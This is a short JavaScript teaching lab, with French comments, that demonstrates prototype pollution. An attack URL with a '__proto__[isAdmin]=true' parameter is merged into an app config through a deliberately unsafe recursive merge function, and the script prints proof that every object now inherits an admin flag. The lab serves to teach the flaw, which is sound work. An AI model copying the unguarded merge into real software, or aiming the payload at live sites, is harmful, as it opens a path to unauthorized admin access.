//-----------------------------------------------
// LAB06 : Prototype Pollution via URL Parameters
//-----------------------------------------------

// 1. THE SETUP (Le Contexte) ---

// Imagine une application web qui a une configuration par défaut.
const appConfig = {
  theme: "light",
  itemsPerPage: 20,
};

// 2. Le vecteur d'attaque (L'URL Malveillante) ---

// L'URL attaquante : https://vulnerable-website.com/?__proto__[isAdmin]=true
// Nous simulons ici le travail du "URL Parser".
// Le parser transforme la chaîne de caractères de l'URL en un objet JavaScript.
// NOTE : Pour le parser, "__proto__" est juste une chaîne de caractères (Key), pas encore le prototype.

const urlParamsFromParser = JSON.parse('{"__proto__": {"isAdmin": true}}');

console.log("--- STEP 1: PARSING ---");
console.log("Parsed URL Params:", urlParamsFromParser);
console.log("Is prototype polluted yet?", {}.isAdmin); // undefined (Pas encore !)

// 3. Le code vulnérable (La Fonction Merge) ---

// C'est cette fonction qui transforme la donnée inoffensive en arme.
const merge = (target, source) => {
  for (let key in source) {
    if (source[key] && typeof source[key] === "object") {
      // LA VULNÉRABILITÉ EST ICI :
      // Si key vaut "__proto__", target[key] accède au vrai Prototype de l'objet !
      if (!target[key]) {
        target[key] = {};
      }

      // On plonge récursivement dans le prototype global
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
};

// 4. L'exploit (L'Exécution) ---

console.log("\n--- STEP 2: MERGING (THE ATTACK) ---");

// L'application fusionne les paramètres de l'URL dans la config de l'application
merge(appConfig, urlParamsFromParser);

console.log("Merge completed.");

// 5. Vérification (La Preuve) ---

console.log("\n--- STEP 3: IMPACT ANALYSIS ---");

// Créons un objet totalement vide, sans rapport avec appConfig
const innocentObject = {};

// Vérifions s'il a hérité de la propriété injectée via l'URL
if (innocentObject.isAdmin) {
  console.log(
    "SUCCESS: L'application est polluée avec les paramètres de l'URL !"
  );
  console.log("innocentObject.isAdmin =", innocentObject.isAdmin);
} else {
  console.log("FAILED");
}

// Pour aller plus loin :
// Si l'application utilisait ce paramètre plus tard...
if (appConfig.isAdmin) {
  console.log("\n IMPACT: appconfig pense que nous sommes admin !");
}
